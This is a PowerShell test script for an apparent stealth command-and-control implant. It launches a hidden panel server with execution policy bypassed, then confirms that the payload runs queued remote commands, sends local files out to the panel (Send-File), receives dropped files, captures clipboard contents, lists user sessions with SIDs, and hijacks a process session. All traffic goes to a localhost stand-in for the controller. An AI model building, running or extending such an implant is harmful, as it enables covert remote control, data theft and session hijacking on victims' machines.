$ErrorActionPreference = 'Stop'
$port = 8099
$root = $PSScriptRoot
$id = "$env:COMPUTERNAME-$env:USERNAME"

$panel = Start-Process powershell.exe -PassThru -WindowStyle Hidden -ArgumentList @(
  '-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', "`"$root\panel.ps1`"", '-Port', $port
)
Start-Sleep -Seconds 2
function Queue([string]$cmd) {
    Invoke-RestMethod -Uri "http://localhost:$port/api/cmd" -Method Post -ContentType 'application/json' `
        -Body (@{ id = $id; cmd = $cmd } | ConvertTo-Json) | Out-Null
}
function RunOnce { & powershell.exe -NoProfile -ExecutionPolicy Bypass -File "$root\payload.ps1" -Once }
try {
    $env:STEALTH_C2 = "http://localhost:$port"

    Queue "Write-Output 'PWNED_MARKER'"; RunOnce
    $state = Invoke-RestMethod -Uri "http://localhost:$port/api/state"
    $out = ($state | Where-Object { $_.id -eq $id }).out
    if ("$out" -notmatch 'PWNED_MARKER') { throw "FAIL cmd: '$out'" }

    $probe = Join-Path $env:TEMP 'probe-send.txt'
    Set-Content $probe 'hello-from-target'
    Queue "Send-File '$probe'"; RunOnce
    $got = Join-Path $root "panel-files\$id\probe-send.txt"
    if (-not (Test-Path $got) -or (Get-Content $got -Raw).Trim() -ne 'hello-from-target') { throw "FAIL Send-File" }

    $up = Join-Path $env:TEMP 'up-test.txt'
    Remove-Item $up -ErrorAction SilentlyContinue
    Invoke-RestMethod -Uri "http://localhost:$port/upload?agent=$([uri]::EscapeDataString($id))&name=up-test.txt" -Method Post `
        -Body ([Text.Encoding]::UTF8.GetBytes('hello-from-panel')) -ContentType 'application/octet-stream' | Out-Null
    RunOnce
    if (-not (Test-Path $up) -or (Get-Content $up -Raw).Trim() -ne 'hello-from-panel') { throw "FAIL Get-RemoteFile" }

    $q1 = Join-Path $env:TEMP 'q1.txt'; $q2 = Join-Path $env:TEMP 'q2.txt'
    Remove-Item $q1, $q2 -ErrorAction SilentlyContinue
    Queue "Set-Content '$q1' a"; Queue "Set-Content '$q2' b"; RunOnce; RunOnce
    if (-not (Test-Path $q1) -or -not (Test-Path $q2)) { throw "FAIL queue" }

    Invoke-RestMethod -Uri "http://localhost:$port/clip?id=$([uri]::EscapeDataString($id))" -Method Post `
        -Body ([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('clip-marker'))) -ContentType 'text/plain' | Out-Null
    $state = Invoke-RestMethod -Uri "http://localhost:$port/api/state"
    if (($state | Where-Object { $_.id -eq $id }).clip -ne 'clip-marker') { throw "FAIL clip" }

    if ((Invoke-WebRequest "http://localhost:$port/ping" -UseBasicParsing).Content -notmatch 'ok') { throw "FAIL ping" }

    Queue "Get-Sessions"; RunOnce
    $state = Invoke-RestMethod -Uri "http://localhost:$port/api/state"
    $out = ($state | Where-Object { $_.id -eq $id }).out
    if ("$out" -notmatch 'S-1-5-') { throw "FAIL sessions: no SID lines in '$out'" }
    if ("$out" -notmatch 'hijack: none') { throw "FAIL sessions: no 'hijack: none' in '$out'" }

    Queue "Hijack-Session ([Diagnostics.Process]::GetCurrentProcess().Id); Unhijack-Session"; RunOnce
    $state = Invoke-RestMethod -Uri "http://localhost:$port/api/state"
    $out = ($state | Where-Object { $_.id -eq $id }).out
    if ("$out" -notmatch 'hijacked') { throw "FAIL hijack: no 'hijacked' in '$out'" }
    if ("$out" -notmatch 'reverted') { throw "FAIL hijack: no 'reverted' in '$out'" }

    Write-Host "PASS: ping, cmd, Send-File, Get-RemoteFile, queue, clip, sessions, hijack"
} finally {
    Stop-Process -Id $panel.Id -Force -ErrorAction SilentlyContinue
}
